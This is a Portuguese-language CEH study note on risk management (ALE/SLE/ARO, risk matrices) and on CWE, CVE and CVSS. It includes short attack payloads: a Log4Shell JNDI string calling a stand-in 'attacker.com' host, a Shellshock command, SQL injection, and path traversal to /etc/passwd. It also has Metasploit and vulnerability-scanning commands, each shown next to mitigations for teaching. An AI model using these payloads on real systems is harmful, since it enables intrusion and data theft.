---
tags:
  - seguranca/fundamentos
  - risco
  - vulnerabilidade
  - cve
  - cwe
  - cvss
  - ale-sle-aro
aliases:
  - Risco e Vulnerabilidades
  - CWE e CVE
  - CVSS
  - Gestão de Risco
  - ALE SLE ARO
categoria: Governança, Compliance e Metodologias
modulo_ceh: "01 - Introduction to Ethical Hacking / 05 - Vulnerability Analysis"
fontes_mescladas:
  - "010.3 - Risco-e-Vulnerabilidades.md"
  - "010.5 - CWE-CVE.md"
  - "Bancos de dados públicos e feeds.md"
data: 2026-12-08
---

# ⚠️ Risco, Vulnerabilidades, CWE e CVE

Conceitos fundamentais de gestão de risco em segurança da informação e sistemas de catalogação de fraquezas e vulnerabilidades mantidos pelo MITRE e NVD.

---

## 1. Conceitos Fundamentais de Risco

### 1.1 🎯 Ativo (*Asset*)
Qualquer coisa de **valor** para a organização:

| Tipo | Exemplos |
| :--- | :--- |
| Dados | Informações de clientes, propriedade intelectual |
| Hardware | Servidores, laptops, switches |
| Software | Aplicações, sistemas operacionais |
| Pessoas | Funcionários, conhecimento |
| Instalações | Data centers, escritórios |
| Reputação | Marca, confiança do cliente |

### 1.2 🐛 Vulnerabilidade (*Vulnerability*)
**Fraqueza** ou **falha** que pode ser explorada:

| Tipo | Exemplos |
| :--- | :--- |
| Técnica | Software desatualizado, buffer overflow, SQLi |
| Humana | Engenharia social, negligência, *insider threat* |
| Física | Falta de controle de acesso, sem CCTV |
| Processual | Falta de políticas, ausência de auditoria |

### 1.3 🎭 Ameaça (*Threat*)
**Potencial** causa de incidente que pode causar dano:

| Tipo | Exemplos |
| :--- | :--- |
| Cibernética | Malware, Ransomware, Phishing, DDoS, APTs |
| Natural | Terremotos, enchentes, incêndios |
| Humana | Erro humano, sabotagem, espionagem |
| Técnica | Falha de hardware, queda de energia |

### 1.4 💥 Risco (*Risk*) e 💔 Impacto (*Impact*)
**Probabilidade** de uma ameaça explorar uma vulnerabilidade e causar impacto:

```text
Risco = Ameaça × Vulnerabilidade × Impacto
Risco (simplificado) = Probabilidade × Impacto

```

* **Exemplo:** Ameaça (`Ransomware`) + Vulnerabilidade (`Servidor Windows desatualizado`) + Impacto (`Perda de dados + parada de operação`) → **Risco = ALTO**.
* **Dimensões do Impacto:**
  * **Financeiro:** Perda de receita, multas, custos de recuperação.
  * **Operacional:** Parada de serviços, perda de produtividade.
  * **Reputacional:** Perda de confiança, dano à marca.
  * **Legal:** Multas LGPD/GDPR, processos judiciais.

---

## 2\. Gestão de Riscos (Processo em 5 Etapas)

```
1. Identificação → 2. Análise → 3. Avaliação → 4. Tratamento → 5. Monitoramento

```

### 2.1 Identificação de Riscos

* **Métodos:** Brainstorming, entrevistas, análise de histórico de incidentes, *Threat modeling*.
* **Exemplo de** **Risk Register** **:**

| ID | Risco      | Ameaça          | Vulnerabilidade   | Prob  | Impacto |
| -- | ---------- | --------------- | ----------------- | ----- | ------- |
| R1 | Ransomware | Malware         | Patches atrasados | Alta  | Alto    |
| R2 | Phishing   | Email malicioso | Falta de treino   | Média | Médio   |

### 2.2 Análise de Riscos: Qualitativa vs. Quantitativa

**Qualitativa (Subjetiva):**

| Probabilidade | Faixa    | Impacto     | Valor         |
| ------------- | -------- | ----------- | ------------- |
| Muito Baixa   | `&lt; 10%`  | Muito Baixo | `&lt; R$ 10k`    |
| Baixa         | `10–30%` | Baixo       | `R$ 10k–50k`  |
| Média         | `30–50%` | Médio       | `R$ 50k–200k` |
| Alta          | `50–70%` | Alto        | `R$ 200k–1M`  |
| Muito Alta    | `&gt; 70%`  | Muito Alto  | `&gt; R$ 1M`     |

**Quantitativa (Numérica) — Fórmula ALE:**

```
ALE = SLE × ARO

SLE (Single Loss Expectancy) = Perda por incidente
ARO (Annual Rate of Occurrence) = Frequência anual

```

* **Exemplo:** Servidor de banco de dados com `SLE = R$ 200.000` e `ARO = 0,3` (30% ao ano) → `ALE = R$ 200.000 × 0,3 = R$ 60.000/ano`.

### 2.3 Avaliação de Riscos (Matriz de Risco)

```
                 IMPACTO
             Baixo  Médio  Alto
        ┌───────┬───────┬──────┐
Alta    │  🟡   │  🟠   │  🔴  │
        ├───────┼───────┼──────┤
Média   │  🟢   │  🟡   │  🟠  │
        ├───────┼───────┼──────┤
Baixa   │  🟢   │  🟢   │  🟡  │
        └───────┴───────┴──────┘

🟢 Baixo: Aceitar | 🟡 Médio: Monitorar | 🟠 Alto: Mitigar | 🔴 Crítico: Mitigar urgentemente

```

### 2.4 Tratamento de Riscos e ROI de Controle

| Opção          | O que faz                     | Exemplo                       |
| -------------- | ----------------------------- | ----------------------------- |
| **Mitigar**    | Reduz probabilidade/impacto   | Instalar EDR, aplicar patches |
| **Transferir** | Passa o risco para terceiros  | Contratar seguro cibernético  |
| **Aceitar**    | Aceita quando custo &gt; impacto | Blog pessoal × CDN            |
| **Evitar**     | Elimina a atividade geradora  | Não usar cloud pública        |

* **Exemplo de ROI de Controle:** Se `ALE = R$ 60.000/ano`, controle custa `R$ 20.000/ano` e reduz o risco em `80%`:
  * Benefício = `R$ 60.000 × 0,8 = R$ 48.000`
  * Custo = `R$ 20.000`
  * **ROI** \= `R$ 48.000 - R$ 20.000 = R$ 28.000` (viável).
* **Exemplo Prático — E-commerce:** Ativo: Sistema de pagamento (`R$ 5M/ano`), Ameaça: SQL Injection, Vulnerabilidade: App sem *input validation*, `SLE = R$ 750.000`, `ARO = 0,4` → `ALE = R$ 300.000/ano`.
  * Mitigação: Pentesting (`R$ 30.000`) + WAF (`R$ 50.000/ano`) + Refatoração (`R$ 100.000`) = `R$ 180.000` (redução de 90%). Novo `ALE = R$ 30.000`, `ROI = R$ 90.000`. Decisão: **Mitigar**.

### 2.5 Monitoramento e Frameworks de Risco

* **KRIs (** **Key Risk Indicators** **):** Nº de tentativas de phishing/mês, tempo médio para aplicar patches críticos, nº de vulnerabilidades críticas abertas, uptime de sistemas críticos.
* **Frameworks de Gestão de Riscos:**
  * **ISO 31000:** Princípios gerais.
  * **ISO 27005:** Risco em segurança da informação (ISO 27001).
  * **FAIR:** Análise quantitativa de risco cibernético.
  * **NIST RMF (6 Etapas):** `1. Categorize` → `2. Select` → `3. Implement` → `4. Assess` → `5. Authorize` → `6. Monitor`.

---

## 3\. CWE, CVE e CVSS

| Sistema  | O que é                                | Foco                                                                 |
| -------- | -------------------------------------- | -------------------------------------------------------------------- |
| **CWE**  | *Common Weakness Enumeration*          | Tipo de fraqueza (causa — analogia: "tipo de doença")                |
| **CVE**  | *Common Vulnerabilities and Exposures* | Vulnerabilidade específica (instância — analogia: "caso específico") |
| **CVSS** | *Common Vulnerability Scoring System*  | Severidade da vulnerabilidade (`0.0` a `10.0`)                       |

### 3.1 🐛 CWE — Common Weakness Enumeration

Estrutura: `CWE-ID → Nome → Descrição → Exemplos → Mitigação`.

**CWE Top 25 — 2023 (Top 10):**

| Rank | CWE-ID    | Nome                       | Impacto             |
| ---- | --------- | -------------------------- | ------------------- |
| 1    | `CWE-787` | Out-of-bounds Write        | RCE                 |
| 2    | `CWE-79`  | Cross-site Scripting (XSS) | Session hijack      |
| 3    | `CWE-89`  | SQL Injection              | Data breach         |
| 4    | `CWE-20`  | Improper Input Validation  | Vários              |
| 5    | `CWE-125` | Out-of-bounds Read         | Info disclosure     |
| 6    | `CWE-78`  | OS Command Injection       | RCE                 |
| 7    | `CWE-416` | Use After Free             | RCE                 |
| 8    | `CWE-22`  | Path Traversal             | Info disclosure     |
| 9    | `CWE-352` | CSRF                       | Ação não autorizada |
| 10   | `CWE-434` | Unrestricted File Upload   | RCE                 |

**Exemplos de CWEs Críticos:**

* **CWE-79 (XSS):** `<div>Bem-vindo, </div>` | Ataque: `?nome=` | Mitigação: *Output encoding*, CSP, *input validation*.
* **CWE-89 (SQLi):** `$query = "SELECT * FROM users WHERE user='" . $_POST['user'] . "'";` | Ataque: `' OR '1'='1' --` | Mitigação: *Prepared Statements*, ORM, *input validation*.
* **CWE-22 (Path Traversal):** `include("/var/www/uploads/" . $_GET['arquivo']);` | Ataque: `?arquivo=../../../../etc/passwd` | Mitigação: Validação de paths, whitelist, chroot/jail.
* **CWE-798 (Hard-Coded Credentials):** `DB_PASSWORD = "admin123"` (❌) vs. `os.environ.get("DB_PASSWORD")` (✅) | Mitigação: Variáveis de ambiente, Vaults (HashiCorp, AWS Secrets Manager).
* **CWE-502 (Deserialization of Untrusted Data):** `pickle.loads(user_input)` (❌) vs. `json.loads(user_input)` (✅).

### 3.2 🚨 CVE — Common Vulnerabilities and Exposures

Formato do ID: `CVE-YYYY-NNNNN` (`CVE` prefixo fixo, `YYYY` ano de atribuição, `NNNNN` número sequencial de 4 a 7 dígitos).

#### CVEs Famosos (Estudo Obrigatório)

* **CVE-2021-44228 — Log4Shell (CVSS 10.0 CRÍTICO):** RCE via JNDI lookup no Apache Log4j 2.x (`2.0-beta9` até `2.14.1`), CWE-502, sem autenticação. Patch: `2.17.1+`.

```
# Payload de ataque
${jndi:ldap://attacker.com/exploit}

# Verificar versão vulnerável
find / -name "log4j-core-*.jar" 2&gt;/dev/null

# Mitigação temporária
export LOG4J_FORMAT_MSG_NO_LOOKUPS=true

```

* **CVE-2017-0144 — EternalBlue (CVSS 9.3 CRÍTICO):** RCE via SMBv1 no Windows Vista → Windows 10 (usado por WannaCry e NotPetya).

```
# Mitigação: 1. Aplicar patch MS17-010 | 2. Desabilitar SMBv1
Set-SmbServerConfiguration -EnableSMB1Protocol $false

```

* **CVE-2014-0160 — Heartbleed (CVSS 7.5 ALTO):** *Memory leak* (roubo de chaves privadas) no OpenSSL `1.0.1` até `1.0.1f`. Patch: `1.0.1g+`, revogar e reemitir certificados SSL.

```
nmap -p 443 --script ssl-heartbleed alvo.com

```

* **CVE-2014-6271 — Shellshock (CVSS 10.0 CRÍTICO):** RCE via variáveis de ambiente Bash (`Bash &lt; 4.3 patch 25`), comum em servidores web com CGI.

```
# Payload de ataque
() { :; }; /bin/bash -c "comando_malicioso"

# Verificar se vulnerável
env x='() { :;}; echo vulnerável' bash -c "echo teste"

```

### 3.3 📊 CVSS — Common Vulnerability Scoring System

| Score        | Severidade | Ação           |
| ------------ | ---------- | -------------- |
| `0.0`        | None       | Nenhuma        |
| `0.1 – 3.9`  | Low        | Monitorar      |
| `4.0 – 6.9`  | Medium     | Planejar patch |
| `7.0 – 8.9`  | High       | Patch urgente  |
| `9.0 – 10.0` | Critical   | Patch imediato |

**Componentes CVSS v3.1:** `AV` (*Attack Vector*: `N/A/L/P`), `AC` (*Attack Complexity*: `L/H`), `PR` (*Privileges Required*: `N/L/H`), `UI` (*User Interaction*: `N/R`), `S` (*Scope*: `U/C`), `C` (*Confidentiality*: `N/L/H`), `I` (*Integrity*: `N/L/H`), `A` (*Availability*: `N/L/H`).

* **Exemplo Log4Shell (** **10.0** **):** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`.

---

## 4\. Bancos de Dados Públicos, Feeds e Ferramentas de CVE

| Fonte / Feed        | URL / Ferramenta                           | Uso                                              |
| ------------------- | ------------------------------------------ | ------------------------------------------------ |
| **NVD**             | `nvd.nist.gov`                             | Base completa de CVEs + CVSS                     |
| **MITRE CVE / CWE** | `cve.mitre.org` / `cwe.mitre.org`          | Listas oficiais de CVEs e fraquezas              |
| **Exploit-DB**      | `exploit-db.com` / `searchsploit`          | Exploits públicos (`searchsploit apache 2.4.29`) |
| **CISA KEV**        | `cisa.gov/known-exploited-vulnerabilities` | CVEs explorados ativamente                       |
| **SecurityFocus**   | Bugtraq                                    | Histórico de vulnerabilidades                    |
| **Rapid7**          | VulnDB                                     | Base de vulnerabilidades                         |
| **Vulners API**     | API / Script Nmap                          | Correlação de versões e CVEs                     |

```
# Nmap — scan de vulnerabilidades
nmap --script vuln 192.168.1.1
nmap --script vulners 192.168.1.1

# Nuclei — scan por templates
nuclei -u https://alvo.com -t cves/
nuclei -u https://alvo.com -t cves/2021/CVE-2021-44228.yaml

# Metasploit — exploits
msf6 &gt; search cve:2021-44228
msf6 &gt; use exploit/multi/http/log4shell_header_injection

```

**Workflow de Gestão de Vulnerabilidades:**

1. **IDENTIFICAR** (Nmap, Nuclei, Nessus, OpenVAS) → 2\. **PRIORIZAR** (CVSS + Exploitabilidade + Impacto) → 3\. **REMEDIAR** (Patch oficial / WAF / IPS / segmentação) → 4\. **VERIFICAR** (Re-scan pós-patch) → 5\. **DOCUMENTAR** (*Vulnerability Register* \+ *Risk Register*).

---

## 5\. Dicas de Prova CEH

* **Fórmula de perda anual esperada:** `ALE = SLE × ARO`.
* **Contratar seguro contra ransomware:** **Transferência de risco**.
* **Custo de mitigar &gt; impacto:** **Aceitar o risco**.
* **ID único para vulnerabilidade específica:** **CVE** | **Categorização de tipos de fraqueza:** **CWE**.
* **CVSS 9.8:** **Critical** | **CVE do WannaCry:** **CVE-2017-0144 (EternalBlue)**.

---

## 🔗 Notas e Laboratórios Relacionados

* [[Modulo\_01\_Introducao\_ao\_Ethical\_Hacking]]
* [[Modulo\_05\_Analise\_de\_Vulnerabilidades]]
* [[Triade\_CIA\_e\_IAAA]]
* [[Defesa\_em\_Profundidade\_e\_Compliance]]
* [[Frameworks\_Seguranca\_CIS\_NIST\_MITRE\_KillChain]]
* [[OWASP\_Top\_10\_e\_Ataques\_Web]]
* [[Port\_Scanning\_Nmap\_e\_NSE]]
* [[Ferramentas\_Ofensivas\_Metasploit\_Nuclei\_e\_Hydra]]